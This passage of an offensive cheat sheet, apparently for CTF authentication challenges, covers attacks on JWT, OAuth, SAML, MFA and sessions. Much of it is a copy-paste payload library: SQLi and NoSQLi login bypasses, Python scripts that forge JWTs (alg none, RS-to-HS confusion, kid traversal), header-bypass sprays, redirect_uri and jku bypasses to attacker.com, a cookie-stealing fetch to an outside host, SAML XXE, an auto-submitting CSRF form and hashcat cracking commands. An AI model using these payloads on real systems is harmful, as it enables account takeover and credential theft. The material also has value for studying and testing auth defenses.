18. **Session fixation via cookie tossing** from subdomain XSS.
19. **OAuth account-link CSRF** → ATO.
20. **WebAuthn rpid relaxed** allowing cross-subdomain.
21. **JWT `crit` header confusion** breaking strict parsers.
22. **JWT timing leak in key compare** — string-equality timing oracle on HMAC.
23. **Magic link URL leak** via in-page third-party script Referer.
24. **OIDC `id_token` algorithm confusion** with leaked HS secret.
25. **Auth header trust** (`X-Forwarded-User`) at internal endpoint reachable from external.

---

## 24. Tools

| Tool                       | Use                                                              |
|----------------------------|------------------------------------------------------------------|
| **jwt.io**                 | Decode/verify JWT (don't paste sensitive ones).                  |
| **jwt_tool**               | Tamper + crack + algorithm-confusion attacks.                    |
| **jwt-cracker**            | Brute HMAC secret.                                                |
| **hashcat -m 16500**        | HMAC-SHA256 crack.                                               |
| **john --format=HMAC-SHA256** | Same.                                                          |
| **PortSwigger JWT Editor** | Burp extension — sign/forge with arbitrary keys.                 |
| **SAMLRaider** (Burp)      | SAML XSW automation.                                              |
| **saml-tracer** (FF/Chrome ext) | Trace SAML exchanges in browser.                            |
| **OWASP Amass**            | Subdomain enum for OAuth recon.                                  |
| **PortSwigger Web Security Academy — JWT (3 labs)**, **OAuth (8 labs)**, **SAML (1 lab)**, **Authentication (8 labs)** | Practice. |
| **HackTricks /pentesting-web/oauth-to-account-takeover** | Reference.                            |
| **PayloadsAllTheThings/JSON Web Token** + **/OAuth Misconfiguration** | Reference.                  |
| **passport** docs (Node)   | Know what they implement to find what they didn't.               |
| **jose.dev** + **jwt.dev** | Educational.                                                      |
| **Authlete docs**          | OAuth/OIDC spec reference.                                       |
| **`openssl`**              | Build/verify keys.                                                |
| **mitmproxy**              | Inspect OAuth flows.                                              |

### 24.1 jwt_tool one-liners

```bash
jwt_tool <jwt>                                # decode
jwt_tool <jwt> -T                             # tamper interactive
jwt_tool <jwt> -X a                           # alg:none
jwt_tool <jwt> -X k -pk pub.pem               # key confusion
jwt_tool <jwt> -X i                           # invalid sig
jwt_tool <jwt> -X s                           # supply your own JWKS
jwt_tool <jwt> -X b                           # blank password
jwt_tool <jwt> -X l                           # LFI in kid
jwt_tool <jwt> -X p                           # spoof kid
jwt_tool <jwt> -X q                           # sql kid
jwt_tool <jwt> -X c                           # command-inj kid
jwt_tool <jwt> -X i -I -pc "name=admin"       # inject claim
jwt_tool <jwt> -C -d wordlist.txt             # crack HS
```

### 24.2 HS crack one-liner

```bash
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -O
john --format=HMAC-SHA256 jwt.txt -w=rockyou.txt
```

### 24.3 RS→HS confusion one-liner

```python
import jwt
pub = open('public.pem','rb').read()
print(jwt.encode({"sub":"admin","role":"admin"}, pub, algorithm="HS256"))
```

(Note: PyJWT ≥2.0 explicitly blocks passing PEM as HS secret. Use legacy version or do it manually with `hmac`.)

```python
import base64, json, hmac, hashlib
pub = open('public.pem','rb').read()
h = base64.urlsafe_b64encode(json.dumps({"alg":"HS256","typ":"JWT"}).encode()).rstrip(b'=')
p = base64.urlsafe_b64encode(json.dumps({"sub":"admin","role":"admin"}).encode()).rstrip(b'=')
m = h + b'.' + p
s = base64.urlsafe_b64encode(hmac.new(pub, m, hashlib.sha256).digest()).rstrip(b'=')
print((m + b'.' + s).decode())
```

---

## 25. Decision tree (top-down per challenge)

```
What's the auth model?
├─ Password form → §1 bypass arsenal; SQLi/NoSQLi; MFA; default creds; race brute
├─ Magic link → §21 reuse / leak / binding
├─ OAuth login → §11–18 redirect/state/code/account-link
├─ SAML → §19 XSW / XXE / comment / sig strip
├─ WebAuthn → §20 rpid / replay / counter
├─ JWT in cookie/header → §6–10 alg confusion / kid / key crack / claim tamper
└─ API key → §22

Then for each:
├─ Pre-auth bug? (default creds, response tamper, header trust) → take admin token
├─ Auth bypass? (SQLi/NoSQLi in login) → take admin token
├─ Reset/recovery bug? → reset victim password → take token
├─ MFA bypass? → finish auth
├─ Session bug? (fixation, no-rotate-on-login) → hijack
├─ OAuth/SAML chain? → cross-trust ATO
└─ JWT? → forge any role/sub → admin
```

---

## 26. Defense → bypass quick map

| Defense                                            | Bypass                                                |
|----------------------------------------------------|-------------------------------------------------------|
| Bcrypt password hashing                            | Use timing/enum/reset/MFA bypass instead of crack     |
| Strict CSP                                          | Doesn't affect auth — XSS still steals cookie         |
| `HttpOnly` cookies                                 | XSS can't read but can `fetch(/api/..)` with creds   |
| `SameSite=Strict`                                  | CSRF dead — pivot to OAuth account-link CSRF         |
| MFA required                                       | Brute via single-packet race; recovery code abuse     |
| Rate limit on login                                 | Single-packet attack past it                          |
| JWT signature check                                 | None/HS-RS-confusion/kid/jku attacks                  |
| OAuth state required                                | Validity check missing? prediction? reuse?            |
| OAuth redirect_uri exact match                     | Path traversal, fragment, open redirect chain         |
| SAML signature                                     | XSW; comment; stripping                                |
| WebAuthn rpid                                       | Cross-subdomain allowed; relaxed origin                |
| Email verified before link                         | Pre-verify race; relink race                          |

---

## 27. Payload library (copy-paste)

### 27.1 SQLi login

```
admin' OR '1'='1'-- -
admin'-- -
admin'#
admin')#
admin' UNION SELECT 1,'admin','$2a$10$<bcrypt-of-known>',1-- -
```

### 27.2 NoSQLi login

```json
{"user":"admin","password":{"$ne":null}}
{"user":"admin","password":{"$gt":""}}
{"user":"admin","password":{"$regex":"^a"}}
{"user":{"$in":["admin","root"]},"password":{"$ne":""}}
```

### 27.3 PHP type juggling magic hashes (for `==` compares)

```
240610708       → md5: 0e462097431906509019562988736854
QNKCDZO         → md5: 0e830400451993494058024219903391
aabg7XSs        → md5: 0e087386482136013740957780965295
```

### 27.4 Header-based auth bypass spray

```
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-User: admin
X-Remote-User: admin
X-Authenticated-User: admin
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-HTTP-Method-Override: GET
```

### 27.5 JWT `none`

```python
import base64, json
h = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=')
p = base64.urlsafe_b64encode(json.dumps({"sub":"admin","role":"admin"}).encode()).rstrip(b'=')
print((h + b'.' + p + b'.').decode())
```

### 27.6 JWT `none` Unicode bypass

```json
{"alg":"none","typ":"JWT"}
{"alg":"None"}
{"alg":"NONE"}
{"alg":"nOnE"}
```

### 27.7 JWT RS→HS confusion (manual HMAC)

```python
import base64, json, hmac, hashlib
pub = open('public.pem','rb').read()
h = base64.urlsafe_b64encode(json.dumps({"alg":"HS256","typ":"JWT"}).encode()).rstrip(b'=')
p = base64.urlsafe_b64encode(json.dumps({"sub":"admin","role":"admin"}).encode()).rstrip(b'=')
m = h + b'.' + p
s = base64.urlsafe_b64encode(hmac.new(pub, m, hashlib.sha256).digest()).rstrip(b'=')
print((m + b'.' + s).decode())
```

### 27.8 JWT `kid` path traversal + empty secret

```python
import base64, json, hmac, hashlib
secret = b''
h = base64.urlsafe_b64encode(json.dumps({"alg":"HS256","kid":"../../../dev/null"}).encode()).rstrip(b'=')
p = base64.urlsafe_b64encode(json.dumps({"sub":"admin"}).encode()).rstrip(b'=')
m = h + b'.' + p
s = base64.urlsafe_b64encode(hmac.new(secret, m, hashlib.sha256).digest()).rstrip(b'=')
print((m + b'.' + s).decode())
```

### 27.9 JWT `jwk` injection

```python
# Generate attacker keypair
# Embed public key as jwk
import base64, json, hmac, hashlib
# (use jwcrypto / cryptography to sign with your private key)
header = {"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"<attacker_n>","e":"AQAB"}}
# ... sign with attacker private key ...
```

### 27.10 JWT `jku` allowlist bypass

```
"jku":"https://target.com@attacker.com/jwks.json"
"jku":"https://attacker.com#@target.com"
"jku":"https://target.com/redirect?url=https://attacker.com/jwks.json"
```

### 27.11 JWT crack

```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
jwt_tool <jwt> -C -d /usr/share/wordlists/rockyou.txt
```

### 27.12 OAuth redirect_uri bypass arsenal

```
https://attacker.com/cb
https://target.com.attacker.com/cb
https://target.com@attacker.com/cb
https://attacker.com#@target.com/cb
https://attacker.com?target.com/cb
https://attacker.com/target.com/cb
https://target.com:80@attacker.com/cb
https://target.com\@attacker.com/cb
https://target.com/cb/../attacker.com
https://target.com/cb#fragment-attacker
https://target.com/redirect?url=https://attacker.com/cb
javascript:alert(1)
data:text/html,<script>fetch('//atk/?c='+document.cookie)</script>
```

### 27.13 SAML XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [<!ENTITY xxe SYSTEM "file:///flag">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>
  ...
</samlp:Response>
```

### 27.14 SAML comment injection

```xml
<saml:NameID>admin<!---->@attacker.com</saml:NameID>
```

### 27.15 Password reset host header poisoning

```http
POST /forgot-password HTTP/1.1
Host: attacker.com
X-Forwarded-Host: attacker.com

email=victim@target.com
```

### 27.16 MFA bypass via param removal

```
POST /verify-otp
otp=000000
```

Drop the otp param entirely; some apps treat missing as success.

### 27.17 OAuth state CSRF

```
1. Attacker → IdP → gets code https://target.com/cb?code=ATTACKER_CODE&state=ATTACKER_STATE
2. Sends link to victim with attacker's code+state.
3. Victim visits, becomes logged in as attacker → uploads sensitive data.
```

### 27.18 Account-link CSRF

```html
<form action="https://target.com/link-google" method="POST">
  <input name="code" value="ATTACKER_GOOGLE_CODE">
  <input name="redirect_uri" value="https://target.com/link">
</form>
<script>document.forms[0].submit()</script>
```

Victim clicks → attacker's Google now linked to victim's account.

### 27.19 JWT decode + tamper one-liner

```bash
echo -n "<jwt>" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

### 27.20 JWT forge via jwt_tool

```bash
jwt_tool <jwt> -T                         # interactive tamper
jwt_tool <jwt> -I -pc "role=admin"        # inject claim role=admin
jwt_tool <jwt> -X k -pk pub.pem -I -pc "role=admin"   # RS→HS + claim inject + sign
```

---

## 28. Pre-attack recon checklist

1. **Map the auth model** — password? OAuth? SAML? JWT? MFA? Magic link? API key?
2. **Find every cookie / token** — decode, classify.
3. **Identify all login endpoints** — primary, mobile, API, admin, OAuth callback, SAML ACS.
4. **Test for username enumeration** — login, register, forgot-password.
5. **Identify error messages** — differential responses (404 vs 401 vs 200 with diff length).
6. **Try default creds** — always.
7. **For JWT**: decode header → check `alg`, `kid`, `jwk`, `jku`, `x5u`. Try `none`. Try crack secret.
8. **For OAuth**: trace full flow with proxy. Note every parameter; tamper each.
9. **For SAML**: install SAMLRaider; check signature wrapping.
10. **For MFA**: check rate-limit, response manipulation, backup codes, race.
11. **For session**: rotation on login? logout invalidation? cross-subdomain?
12. **For reset**: host header poison? token reuse? predictable token?
13. **Check `/.well-known/openid-configuration`** if OIDC.
14. **Check `/jwks.json`** for public keys (used in RS→HS confusion).
15. **Check JS bundle** for hardcoded secrets, client IDs, API keys.

---

## 29. One-request fingerprint spray

For an unknown auth challenge:

```http
POST /api/login HTTP/1.1
Host: target.com
Content-Type: application/json
Cookie: PROBE-SESSION=test
X-Forwarded-User: probe-admin
X-Original-URL: /admin
X-HTTP-Method-Override: GET
Authorization: Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.

{"username":{"$ne":null},"password":{"$ne":null}}
```

(SQLi/NoSQLi + JWT none + header bypasses + override headers all in one.) Read every response field, status, length. Then pick which surface to drill into.

---

## 30. Common gotchas & one-liners

- **JWT `alg:none` is widely blocked** but the Unicode/case-confusion variants slip through. Try all.
- **RS→HS confusion requires the public key in the exact format the server uses** — PEM with newlines, no headers, etc. Try all variants.
- **Public keys often live at `/jwks.json`, `/.well-known/jwks.json`, `/auth/jwks`, `/oauth2/keys`** — first thing to fetch.
- **jwt.io is fine for non-sensitive JWTs** but the site caches everything. Don't paste production tokens.
- **Burp JWT Editor** is the fastest forge tool — installs as a Burp extension.
- **OAuth `redirect_uri` is the highest-paying single bug in real bug bounty** — many bypass variants. Always test.
- **OAuth `state` not validated = login CSRF** — even with PKCE, state CSRF still applies.
- **SAML XSW** is hard to do manually — use SAMLRaider extension.
- **Bcrypt vs MD5**: if password hashes are bcrypt, don't try to crack them. Pivot.
- **Password reset tokens are usually shorter** than session tokens — sometimes crackable.
- **Email verification tokens often reused** — try once, check if the link still works.
- **Magic links** sent via email — check if the link binds to the requesting browser (IP/UA/cookie). Most don't.
- **OAuth account-link CSRF** is the modern Equifax-class bug. Test every "Link <provider>" endpoint.
- **`SameSite=Lax` cookies** still get sent on top-level navigation — OAuth flows almost always involve top-level redirects → cookies sent → CSRF works for OAuth even with Lax.
- **Token in URL** → check Referer, browser history, server logs (via LFI/XXE), third-party scripts.
- **JWT crack with HC takes seconds** for `secret` / `key` / `password`. Always try a small dictionary first.
- **For MFA brute via race**, the same OTP often locks out the user — use *different* OTPs per request, not the same one.
- **OAuth IdPs differ on email verification**: Google verifies, GitHub partially, Microsoft partially, Twitter doesn't. Cross-IdP confusion = ATO.
- **Refresh tokens are gold** — if leaked, persistent ATO without further interaction.
- **CSRF token bound to session** → if session is fixated, CSRF token still usable.
- **MFA "remember device" cookies** are often unsigned. Try setting them manually.
- **Multi-step auth** (password → device → MFA → done) — try directly accessing the final step. Cookies often carry just-enough credentials.
- **`Authorization: Bearer null`** sometimes accepted as anonymous; sometimes as auth.
- **Empty Authorization header** sometimes bypasses to anon when middleware expects "no auth header" pattern.
- **JWT body has `exp` but verifier doesn't validate** — try `exp=0` and `exp=9999999999`.
- **OIDC `iss` validation is often missing** — forge ID tokens from a different issuer.
- **For SAML**: AssertionConsumerService URL often doesn't require auth → spray crafted assertions.
- **WebAuthn `userVerification: discouraged`** vs `required` — many apps say required but verify only `present`.
- Always test **the exact same flow twice** — sometimes auth state lingers.
- **For session fixation**: confirm by setting cookie pre-login, logging in, checking if cookie value stayed the same. If it did → vulnerable.
- **Look for `/oauth/authorize` GET** — if it accepts GET with custom params, you can craft a phishing link.
- **API key in subdomain**: `https://api.target.com` may share auth with `https://target.com` but with different policies → cross-domain bug.

---

## 31. Sources / further reading (keep offline)

- **PortSwigger Web Security Academy** — Authentication, JWT, OAuth, SAML labs.
- **PortSwigger blog** — JWT/OAuth research.
- **HackTricks /pentesting-web/oauth-to-account-takeover** and **/pentesting-web/saml-attacks**.
- **PayloadsAllTheThings/JSON Web Token** + **/OAuth Misconfiguration**.
- **jwt_tool docs**.
- **SAMLRaider GitHub**.
- **OWASP Cheat Sheets** — Authentication, JWT, SAML, OAuth, Session Management.
- **RFC 6749** (OAuth 2.0), **RFC 7636** (PKCE), **RFC 7519** (JWT), **RFC 7517** (JWK), **RFC 8252** (Native Apps).
- **OpenID Connect spec** (openid.net).
- **SAML 2.0 Core spec**.
- **Auth0 / Okta / Microsoft docs** — they document their own implementations.
- **Daniel Fett research** — OAuth/OIDC threat models.
- **Alex Birsan's "Dependency Confusion"** for adjacent supply-chain auth-trust.
- **Frans Rosén, "OAuth account hijack"** — multiple bug bounty writeups.
- **Egor Homakov** — historic OAuth attack research.
- **Inon Shkedy — "OWASP API Security Top 10"** — auth-adjacent.
- **NCC Group / Doyensec / Trail of Bits** — modern JWT/OAuth research.
- **HackerOne disclosed reports** — search "OAuth", "SAML", "JWT", "account takeover". Pay attention to Shopify, Slack, GitLab, GitHub, Microsoft, Google.
- **DiceCTF / SekaiCTF / Real-World CTF / N1CTF** — modern auth/JWT chains.
- **JWT cheatsheet on assured.se** (Daniel Stenberg / Common Sec).
- **`@PortSwigger`'s SSO research** — yearly Top 10.

---

**Print this. Drill the §0 5-step identification + §6 JWT decode + §11 OAuth flow trace until you can fingerprint an auth model in <60 seconds. Hard auth CTF = the same JWT/OAuth/SAML bug you already know, behind one more validation layer. JWT `kid` path-traversal + RS256→HS256 + OAuth `redirect_uri` bypass + SAML XSW = 80% of CTF auth wins.**
